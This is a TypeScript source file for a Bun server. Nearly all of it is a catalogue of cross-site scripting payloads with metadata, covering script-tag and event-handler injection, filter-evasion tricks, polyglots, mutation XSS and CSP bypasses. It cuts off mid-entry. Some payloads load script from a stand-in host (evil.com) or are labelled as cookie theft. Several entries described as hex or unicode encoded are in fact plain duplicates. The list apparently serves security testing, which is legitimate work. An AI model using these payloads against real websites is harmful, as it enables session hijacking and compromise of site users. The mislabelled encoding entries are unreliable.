// @bun
// index.ts
var {serve } = globalThis.Bun;
var XSS_PAYLOADS = [
  {
    id: "SCR-001",
    payload: "<script>alert(1)</script>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Basic script tag injection",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SCR-002",
    payload: "<script>alert(document.cookie)</script>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Cookie stealing via script",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SCR-003",
    payload: "<script src=http://evil.com/xss.js></script>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "External script inclusion",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "SCR-004",
    payload: "<ScRiPt>alert(1)</ScRiPt>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Mixed case script tag bypass",
    severity: "critical",
    bypassTechnique: "case-variation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SCR-005",
    payload: "<script >alert(1)</script >",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Space in tag name bypass",
    severity: "critical",
    bypassTechnique: "whitespace-injection",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SCR-006",
    payload: "<script/script>alert(1)</script>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Slash variation bypass",
    severity: "critical",
    bypassTechnique: "tag-variation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SCR-007",
    payload: "<script\x00>alert(1)</script>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["ie", "edge"],
    description: "Null byte injection (IE)",
    severity: "critical",
    bypassTechnique: "null-byte",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SCR-008",
    payload: "<scr<script>ipt>alert(1)</scr</script>ipt>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Nested script tag filter bypass",
    severity: "critical",
    bypassTechnique: "nesting",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SCR-009",
    payload: "</title><script>alert(1)</script>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Tag breaking for context escape",
    severity: "critical",
    bypassTechnique: "context-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SCR-010",
    payload: "</textarea><script>alert(1)</script>",
    category: "script-tag",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Textarea break out",
    severity: "critical",
    bypassTechnique: "context-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-001",
    payload: "<img src=x onerror=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Image onerror event handler",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-002",
    payload: "<svg onload=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "SVG onload event handler",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-003",
    payload: "<body onload=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Body onload event handler",
    severity: "high",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-004",
    payload: "<input onfocus=alert(1) autofocus>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Input autofocus trigger",
    severity: "high",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-005",
    payload: "<marquee onstart=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Marquee onstart event",
    severity: "high",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-006",
    payload: "<video><source onerror=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Video source error event",
    severity: "high",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-007",
    payload: "<audio src=x onerror=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Audio error event handler",
    severity: "high",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-008",
    payload: "<details open ontoggle=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["chrome", "firefox", "edge"],
    description: "Details toggle event (modern)",
    severity: "high",
    bypassTechnique: "none",
    requiresInteraction: true,
    cspBypass: false
  },
  {
    id: "EVT-009",
    payload: "<div onpointerover=alert(1)>hover me</div>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Pointer over event (requires hover)",
    severity: "medium",
    bypassTechnique: "none",
    requiresInteraction: true,
    cspBypass: false
  },
  {
    id: "EVT-010",
    payload: "<img src=x onerror=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Unicode escape in handler",
    severity: "critical",
    bypassTechnique: "unicode-escape",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-011",
    payload: "<svg/onload=alert(1)>",
    category: "event-handler",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Slash instead of space bypass",
    severity: "critical",
    bypassTechnique: "separator-variation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "EVT-012",
    payload: "<img src=x onerror=alert(1)>",
    category: "event-handler",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Hex encoded angle brackets",
    severity: "critical",
    bypassTechnique: "hex-encoding",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "URI-001",
    payload: "javascript:alert(1)",
    category: "javascript-uri",
    context: ["href", "src", "action", "url"],
    browser: ["ie", "edge-old"],
    description: "Basic javascript: URI",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "URI-002",
    payload: "javascript:alert(document.cookie)",
    category: "javascript-uri",
    context: ["href", "src", "action", "url"],
    browser: ["ie", "edge-old"],
    description: "Cookie theft via javascript: URI",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "URI-003",
    payload: "java\tscript:alert(1)",
    category: "javascript-uri",
    context: ["href", "src", "action", "url"],
    browser: ["ie", "edge-old"],
    description: "Tab in protocol bypass",
    severity: "critical",
    bypassTechnique: "whitespace-injection",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "URI-004",
    payload: `java
script:alert(1)`,
    category: "javascript-uri",
    context: ["href", "src", "action", "url"],
    browser: ["ie"],
    description: "Newline in protocol bypass",
    severity: "critical",
    bypassTechnique: "whitespace-injection",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "URI-005",
    payload: "&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;",
    category: "javascript-uri",
    context: ["href", "src", "action", "url"],
    browser: ["ie", "edge-old"],
    description: "HTML entity encoded javascript:",
    severity: "critical",
    bypassTechnique: "html-entity-encode",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "URI-006",
    payload: "&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3a;&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;",
    category: "javascript-uri",
    context: ["href", "src", "action", "url"],
    browser: ["ie", "edge-old"],
    description: "Hex entity encoded javascript:",
    severity: "critical",
    bypassTechnique: "hex-entity-encode",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "DAT-001",
    payload: "data:text/html,<script>alert(1)</script>",
    category: "data-uri",
    context: ["href", "src", "url"],
    browser: ["firefox", "chrome"],
    description: "Data URI with HTML content",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "DAT-002",
    payload: "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    category: "data-uri",
    context: ["href", "src", "url"],
    browser: ["firefox", "chrome"],
    description: "Base64 encoded data URI",
    severity: "critical",
    bypassTechnique: "base64-encode",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "DAT-003",
    payload: "data:text/html;charset=utf-8,%3Cscript%3Ealert(1)%3C/script%3E",
    category: "data-uri",
    context: ["href", "src", "url"],
    browser: ["firefox", "chrome"],
    description: "URL encoded data URI",
    severity: "critical",
    bypassTechnique: "url-encoding",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "ATT-001",
    payload: '" onclick="alert(1)',
    category: "attribute",
    context: ["attribute-value"],
    browser: ["all"],
    description: "Attribute breakout with event handler",
    severity: "critical",
    bypassTechnique: "context-break",
    requiresInteraction: true,
    cspBypass: false
  },
  {
    id: "ATT-002",
    payload: '" onmouseover="alert(1)',
    category: "attribute",
    context: ["attribute-value"],
    browser: ["all"],
    description: "Mouseover attribute injection",
    severity: "medium",
    bypassTechnique: "context-break",
    requiresInteraction: true,
    cspBypass: false
  },
  {
    id: "ATT-003",
    payload: '" autofocus onfocus="alert(1)',
    category: "attribute",
    context: ["attribute-value"],
    browser: ["all"],
    description: "Autofocus trigger injection",
    severity: "high",
    bypassTechnique: "context-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ATT-004",
    payload: '" accesskey="x" onclick="alert(1)',
    category: "attribute",
    context: ["attribute-value"],
    browser: ["all"],
    description: "Access key trigger injection",
    severity: "medium",
    bypassTechnique: "context-break",
    requiresInteraction: true,
    cspBypass: false
  },
  {
    id: "ATT-005",
    payload: '"><script>alert(1)</script>',
    category: "attribute",
    context: ["attribute-value", "html-body"],
    browser: ["all"],
    description: "Full attribute close and script inject",
    severity: "critical",
    bypassTechnique: "context-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ATT-006",
    payload: "'-alert(1)-'",
    category: "attribute",
    context: ["javascript-string", "script-block"],
    browser: ["all"],
    description: "JavaScript string breakout",
    severity: "high",
    bypassTechnique: "string-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ATT-007",
    payload: "'-prompt(1)-'",
    category: "attribute",
    context: ["javascript-string", "script-block"],
    browser: ["all"],
    description: "Prompt via string breakout",
    severity: "high",
    bypassTechnique: "string-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ATT-008",
    payload: '"-confirm(1)-"',
    category: "attribute",
    context: ["javascript-string", "script-block"],
    browser: ["all"],
    description: "Confirm via string breakout",
    severity: "high",
    bypassTechnique: "string-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-001",
    payload: "<svg onload=alert(1)>",
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "Basic SVG onload",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-002",
    payload: "<svg/onload=alert(1)>",
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "SVG with slash separator",
    severity: "critical",
    bypassTechnique: "separator-variation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-003",
    payload: `<svg 
onload=alert(1)>`,
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "SVG with newline before handler",
    severity: "critical",
    bypassTechnique: "newline-injection",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-004",
    payload: "<svg><script>alert(1)</script></svg>",
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "Script inside SVG",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-005",
    payload: "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "SVG animate event",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-006",
    payload: "<svg><set onbegin=alert(1) attributeName=x dur=1s>",
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "SVG set element event",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-007",
    payload: '<svg><handler xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load" ev:observe="document">alert(1)</handler></svg>',
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["firefox", "old-browsers"],
    description: "SVG XML event handler",
    severity: "critical",
    bypassTechnique: "xml-events",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-008",
    payload: '<svg><a xlink:href="javascript:alert(1)"><text x="20" y="20">Click</text></a></svg>',
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "SVG anchor with javascript: href",
    severity: "high",
    bypassTechnique: "none",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "SVG-009",
    payload: '<svg><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></body></foreignObject></svg>',
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "SVG foreignObject with HTML",
    severity: "critical",
    bypassTechnique: "foreign-object",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "SVG-010",
    payload: '<svg><use xlink:href="data:image/svg+xml,<svg onload=alert(1)>"/>',
    category: "svg",
    context: ["html", "html-body", "svg"],
    browser: ["all"],
    description: "SVG use with data URI",
    severity: "critical",
    bypassTechnique: "data-uri",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "BYP-001",
    payload: "<ScrIpT>alert(1)</ScrIpT>",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Mixed case bypass",
    severity: "critical",
    bypassTechnique: "case-variation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-002",
    payload: "<SCRIPT>alert(1)</SCRIPT>",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Uppercase only bypass",
    severity: "critical",
    bypassTechnique: "case-variation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-003",
    payload: "<script>alert(1)</script >",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Trailing space in close tag",
    severity: "critical",
    bypassTechnique: "whitespace-variation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-004",
    payload: "<img/src=x onerror=alert(1)>",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Slash as space replacement",
    severity: "critical",
    bypassTechnique: "separator-variation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-005",
    payload: "<script\x00>alert(1)</script\x00>",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["ie", "edge"],
    description: "Null bytes in tags",
    severity: "critical",
    bypassTechnique: "null-byte",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-006",
    payload: '"><script>alert(1)</script>',
    category: "bypass",
    context: ["attribute-value", "html-body"],
    browser: ["all"],
    description: "Quote break out",
    severity: "critical",
    bypassTechnique: "context-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-007",
    payload: "'-alert(1)//",
    category: "bypass",
    context: ["javascript-string", "script-block"],
    browser: ["all"],
    description: "Single quote break with comment",
    severity: "high",
    bypassTechnique: "string-break",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-008",
    payload: '<img """><script>alert(1)</script>">',
    category: "bypass",
    context: ["attribute-value", "html-body"],
    browser: ["all"],
    description: "Multiple quote confusion",
    severity: "critical",
    bypassTechnique: "quote-confusion",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-009",
    payload: `<script>a=/XSS/
alert(a.source)</script>`,
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Regex-based keyword avoidance",
    severity: "high",
    bypassTechnique: "keyword-evasion",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-010",
    payload: "<script>alert(1)</script>",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Hex-encoded angle brackets",
    severity: "critical",
    bypassTechnique: "hex-encoding",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-011",
    payload: "%3Cscript%3Ealert(1)%3C/script%3E",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "URL-encoded angle brackets",
    severity: "critical",
    bypassTechnique: "url-encoding",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-012",
    payload: "<script>String.fromCharCode(97,108,101,114,116,40,49,41)</script>",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "fromCharCode to avoid detection",
    severity: "high",
    bypassTechnique: "encoding-evasion",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-013",
    payload: '<script>eval(atob("YWxlcnQoMSk="))</script>',
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Base64 eval evasion",
    severity: "high",
    bypassTechnique: "base64-evasion",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-014",
    payload: '<script>top["al"+"ert"](1)</script>',
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "String concatenation bypass",
    severity: "high",
    bypassTechnique: "string-splitting",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-015",
    payload: "<script>window['alert'](1)</script>",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Bracket notation bypass",
    severity: "high",
    bypassTechnique: "bracket-notation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-016",
    payload: "<!--<script>alert(1)</script>-->",
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "HTML comment wrapper bypass",
    severity: "critical",
    bypassTechnique: "comment-wrapper",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-017",
    payload: '"><sc<script>ript>alert(1)</sc</script>ript>',
    category: "bypass",
    context: ["attribute-value", "html-body"],
    browser: ["all"],
    description: "Nested tag filter bypass",
    severity: "critical",
    bypassTechnique: "nested-tags",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-018",
    payload: '<img src= x onerror = " alert ( 1 ) ">',
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Excessive spacing bypass",
    severity: "critical",
    bypassTechnique: "space-padding",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "BYP-019",
    payload: '<script/ src="http://evil.com/xss.js"></script/>',
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Slash variations in script",
    severity: "critical",
    bypassTechnique: "slash-variation",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "BYP-020",
    payload: '<object data="javascript:alert(1)">',
    category: "bypass",
    context: ["html", "html-body"],
    browser: ["ie", "edge-old"],
    description: "Object tag with javascript: data",
    severity: "critical",
    bypassTechnique: "alternative-tag",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "POL-001",
    payload: `"'><script>alert(1)</script>`,
    category: "polyglot",
    context: ["html", "attribute-value", "script-block", "html-body"],
    browser: ["all"],
    description: "Universal polyglot payload",
    severity: "critical",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "POL-002",
    payload: `'"><script>alert(document.cookie)</script>`,
    category: "polyglot",
    context: ["html", "attribute-value", "script-block", "html-body"],
    browser: ["all"],
    description: "Polyglot with cookie theft",
    severity: "critical",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "POL-003",
    payload: `'"><img src=x onerror=alert(1)>`,
    category: "polyglot",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Polyglot with img handler",
    severity: "critical",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "POL-004",
    payload: `'"><svg/onload=alert(1)>`,
    category: "polyglot",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Polyglot with svg handler",
    severity: "critical",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "POL-005",
    payload: "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!><sVg/<sVg/oNloAd=alert()//>>",
    category: "polyglot",
    context: ["html", "attribute-value", "href", "url", "html-body"],
    browser: ["all"],
    description: "Rsnake polyglot (famous)",
    severity: "critical",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "POL-006",
    payload: '"--> </Title/</Style/</Script/</TextArea/</NoScript><Svg/OnLoad=alert(1)>',
    category: "polyglot",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Multi-context breaker polyglot",
    severity: "critical",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "POL-007",
    payload: `'">><marquee loop=1 width=0 onfinish=alert(1)>`,
    category: "polyglot",
    context: ["html", "attribute-value", "html-body"],
    browser: ["all"],
    description: "Marquee event polyglot",
    severity: "high",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "POL-008",
    payload: `"'></style></script><script>alert(1)</script>`,
    category: "polyglot",
    context: ["html", "attribute-value", "style", "script-block", "html-body"],
    browser: ["all"],
    description: "Style/script closer polyglot",
    severity: "critical",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "POL-009",
    payload: "'-alert(1)-'-'-alert(1)-'",
    category: "polyglot",
    context: ["javascript-string", "script-block", "attribute-value"],
    browser: ["all"],
    description: "JavaScript string polyglot",
    severity: "high",
    bypassTechnique: "polyglot",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "POL-010",
    payload: `javascript:alert(1)"' onmouseover="alert(1) ">`,
    category: "polyglot",
    context: ["href", "attribute-value", "url", "html-body"],
    browser: ["all"],
    description: "Multi-vector polyglot",
    severity: "critical",
    bypassTechnique: "polyglot",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "MUT-001",
    payload: '<noscript><p title="</noscript><img src=x onerror=alert(1)">',
    category: "mxss",
    context: ["html", "html-body"],
    browser: ["ie", "edge", "firefox"],
    description: "Noscript mutation XSS",
    severity: "critical",
    bypassTechnique: "mutation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "MUT-002",
    payload: "<math><mtext></textarea><img src=x onerror=alert(1)>",
    category: "mxss",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Math mtext mutation",
    severity: "critical",
    bypassTechnique: "mutation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "MUT-003",
    payload: '<noscript><p title="</noscript><svg onload=alert(1)">',
    category: "mxss",
    context: ["html", "html-body"],
    browser: ["ie", "edge", "firefox"],
    description: "Noscript SVG mutation",
    severity: "critical",
    bypassTechnique: "mutation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "MUT-004",
    payload: '<div style="background:url(&quot;</div><img src=x onerror=alert(1)>)">',
    category: "mxss",
    context: ["html", "style", "html-body"],
    browser: ["ie"],
    description: "Style mutation XSS",
    severity: "critical",
    bypassTechnique: "mutation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "MUT-005",
    payload: '<table><background="javascript:alert(1)">',
    category: "mxss",
    context: ["html", "html-body"],
    browser: ["old-browsers"],
    description: "Table background mutation",
    severity: "high",
    bypassTechnique: "mutation",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "MUT-006",
    payload: "<xmp><style><img src=x onerror=alert(1)>",
    category: "mxss",
    context: ["html", "html-body"],
    browser: ["ie", "edge"],
    description: "XMP style mutation",
    severity: "critical",
    bypassTechnique: "mutation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "MUT-007",
    payload: "<image src=x onerror=alert(1)>",
    category: "mxss",
    context: ["html", "html-body"],
    browser: ["ie"],
    description: "Image tag mutation",
    severity: "high",
    bypassTechnique: "mutation",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "CSP-001",
    payload: '<script src="https://cdn.jsdelivr.net/npm/axios/dist/axios.min.js"></script>',
    category: "csp-bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "CDN script include (if whitelisted)",
    severity: "high",
    bypassTechnique: "trusted-cdn",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "CSP-002",
    payload: '<link rel="preload" href="data:text/html,<script>parent.alert(1)</script>" as="script">',
    category: "csp-bypass",
    context: ["html", "html-body"],
    browser: ["chrome"],
    description: "Link preload CSP bypass",
    severity: "high",
    bypassTechnique: "link-preload",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "CSP-003",
    payload: '<meta http-equiv="refresh" content="0;url=data:text/html,<script>alert(1)</script>">',
    category: "csp-bypass",
    context: ["html", "html-body"],
    browser: ["firefox"],
    description: "Meta refresh to data URI",
    severity: "high",
    bypassTechnique: "meta-refresh",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "CSP-004",
    payload: '<iframe srcdoc="<script>alert(1)</script>">',
    category: "csp-bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "iframe srcdoc (if frame-src allows)",
    severity: "high",
    bypassTechnique: "iframe-srcdoc",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "CSP-005",
    payload: '<script src="https://ajax.googleapis.com/ajax/libs/jquery/3.6.0/jquery.min.js"></script>',
    category: "csp-bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "jQuery CDN include (if allowed)",
    severity: "medium",
    bypassTechnique: "trusted-library",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "CSP-006",
    payload: '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
    category: "csp-bypass",
    context: ["html", "html-body"],
    browser: ["firefox"],
    description: "Object data URI bypass",
    severity: "high",
    bypassTechnique: "object-data",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "CSP-007",
    payload: '<embed src="data:text/html,<script>alert(1)</script>">',
    category: "csp-bypass",
    context: ["html", "html-body"],
    browser: ["firefox"],
    description: "Embed data URI bypass",
    severity: "high",
    bypassTechnique: "embed-data",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "CSP-008",
    payload: '<a href="data:text/html,<script>alert(1)</script>">click</a>',
    category: "csp-bypass",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Anchor data URI (user interaction)",
    severity: "medium",
    bypassTechnique: "anchor-data",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "ENC-001",
    payload: "%3Cscript%3Ealert(1)%3C/script%3E",
    category: "encoded",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "URL encoded script tag",
    severity: "critical",
    bypassTechnique: "url-encoding",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ENC-002",
    payload: "&lt;script&gt;alert(1)&lt;/script&gt;",
    category: "encoded",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "HTML entity encoded (may be decoded)",
    severity: "medium",
    bypassTechnique: "html-entity",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ENC-003",
    payload: "<script>alert(1)</script>",
    category: "encoded",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Unicode escaped script tag",
    severity: "critical",
    bypassTechnique: "unicode-escape",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ENC-004",
    payload: "<script>alert(1)</script>",
    category: "encoded",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Hex escaped script tag",
    severity: "critical",
    bypassTechnique: "hex-escape",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ENC-005",
    payload: "&#60;script&#62;alert(1)&#60;/script&#62;",
    category: "encoded",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Decimal entity encoded",
    severity: "medium",
    bypassTechnique: "decimal-entity",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ENC-006",
    payload: "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
    category: "encoded",
    context: ["html", "html-body"],
    browser: ["all"],
    description: "Hex entity encoded",
    severity: "medium",
    bypassTechnique: "hex-entity",
    requiresInteraction: false,
    cspBypass: false
  },
  {
    id: "ENC-007",
    payload: '<a href="&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3a;&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;">click</a>',
    category: "encoded",
    context: ["html", "href", "html-body"],
    browser: ["ie", "edge-old"],
    description: "Entity encoded javascript: in href",
    severity: "critical",
    bypassTechnique: "entity-encoded-uri",
    requiresInteraction: true,
    cspBypass: true
  },
  {
    id: "EMB-001",
    payload: '<iframe src="javascript:alert(1)">',
    category: "embedded-content",
    context: ["html", "html-body"],
    browser: ["ie", "edge-old"],
    description: "Iframe javascript: src",
    severity: "critical",
    bypassTechnique: "none",
    requiresInteraction: false,
    cspBypass: true
  },
  {
    id: "EMB-002",
